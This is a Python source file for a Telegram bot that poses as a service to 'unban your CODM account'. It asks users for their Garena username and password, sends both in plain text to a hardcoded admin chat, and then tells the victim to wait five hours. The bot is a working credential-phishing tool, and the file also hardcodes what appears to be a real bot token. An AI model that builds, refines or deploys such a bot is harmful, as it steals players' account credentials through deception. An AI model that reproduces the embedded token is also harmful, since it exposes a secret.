import logging
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    ConversationHandler,
    ContextTypes,
    filters,
)
import json
import os

# Enable logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Load config
CONFIG_FILE = 'bot_config.json'

def load_config():
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, 'r') as f:
            return json.load(f)
    return {
        "BOT_TOKEN": "8670991806:AAGxOBhF6YMe7w6DSprsO7T63sddVxtHKis",
        "ADMIN_ID": 8541282834,
        "OWNER_ID": 8541282834
    }

config = load_config()
BOT_TOKEN = config.get("BOT_TOKEN")
ADMIN_ID = config.get("ADMIN_ID")
OWNER_ID = config.get("OWNER_ID")

# Conversation states
USERNAME, PASSWORD = range(2)

# Store user data temporarily
user_data_store = {}

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Start command - show welcome message with PROCEED button"""
    user = update.effective_user
    
    # Check if user is admin
    if user.id == ADMIN_ID:
        await update.message.reply_text(
            "🔐 Welcome Admin! Use /admin to view notifications.",
            parse_mode="HTML"
        )
        return ConversationHandler.END
    
    # Regular user
    keyboard = [
        [InlineKeyboardButton("PROCEED", callback_data="proceed")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "THIS IS A BOT TO UNBAN YOUR CODM ACCOUNT\n\n"
        "Click PROCEED to continue.",
        reply_markup=reply_markup,
        parse_mode="HTML"
    )
    
    return ConversationHandler.END

async def proceed_button(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Handle PROCEED button click"""
    query = update.callback_query
    await query.answer()
    
    user = query.from_user
    user_id = user.id
    username_display = user.username or f"User_{user_id}"
    
    # Store user info
    user_data_store[user_id] = {
        "user_id": user_id,
        "first_name": user.first_name,
        "last_name": user.last_name,
        "username": username_display,
        "garena_username": None,
        "password": None
    }
    
    await query.edit_message_text(
        "PLEASE ENTER YOUR GARENA USERNAME:"
    )
    
    return USERNAME

async def get_username(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Get Garena username from user"""
    user_id = update.effective_user.id
    username = update.message.text
    
    if user_id in user_data_store:
        user_data_store[user_id]["garena_username"] = username
    
    await update.message.reply_text(
        "PLEASE ENTER YOUR PASSWORD:"
    )
    
    return PASSWORD

async def get_password(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Get password from user and process"""
    user_id = update.effective_user.id
    password = update.message.text
    
    if user_id in user_data_store:
        user_data_store[user_id]["password"] = password
        user_info = user_data_store[user_id]
        
        # Send to admin
        admin_message = (
            f"📱 <b>New Unban Request</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>Telegram User:</b> @{user_info['username']}\n"
            f"<b>User ID:</b> <code>{user_id}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━━\n"
            f"<b>USERNAME:</b> <code>{user_info['garena_username']}</code>\n"
            f"<b>PASSWORD:</b> <code>{password}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━━"
        )
        
        try:
            await context.bot.send_message(
                chat_id=ADMIN_ID,
                text=admin_message,
                parse_mode="HTML"
            )
        except Exception as e:
            logger.error(f"Failed to send admin notification: {e}")
        
        # Clean up user data after sending
        del user_data_store[user_id]
    
    await update.message.reply_text(
        "CONTINUE"
    )
    
    # Wait message
    await update.message.reply_text(
        "⏳ WAIT AFTER 5 HOURS TO UNBAN YOUR ACCOUNT\n\n"
        "Your account unbanning process has started. Please wait for 5 hours.",
        parse_mode="HTML"
    )
    
    return ConversationHandler.END

async def cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    """Cancel conversation"""
    user_id = update.effective_user.id
    if user_id in user_data_store:
        del user_data_store[user_id]
    
    await update.message.reply_text(
        "❌ Process cancelled."
    )
    return ConversationHandler.END

async def admin_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Admin command - show stored data"""
    user_id = update.effective_user.id
    
    if user_id != ADMIN_ID:
        await update.message.reply_text(
            "❌ You are not authorized to use this command."
        )
        return
    
    if not user_data_store:
        await update.message.reply_text(
            "📭 No pending requests."
        )
        return
    
    message = "📋 <b>Pending Requests:</b>\n\n"
    for uid, data in user_data_store.items():
        message += (
            f"<b>Username:</b> {data['garena_username']}\n"
            f"<b>User:</b> @{data['username']}\n"
            f"─────────────────\n"
        )
    
    await update.message.reply_text(message, parse_mode="HTML")

def main() -> None:
    """Start the bot"""
    # Check config
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        logger.error("❌ BOT_TOKEN not configured! Update bot_config.json")
        return
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Conversation handler
    conv_handler = ConversationHandler(
        entry_points=[
            CommandHandler("start", start),
            CallbackQueryHandler(proceed_button, pattern="^proceed$")
        ],
        states={
            USERNAME: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, get_username)
            ],
            PASSWORD: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, get_password)
            ],
        },
        fallbacks=[CommandHandler("cancel", cancel)],
    )
    
    # Add handlers
    application.add_handler(conv_handler)
    application.add_handler(CommandHandler("admin", admin_command))
    
    # Start polling
    logger.info("🚀 Bot started!")
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
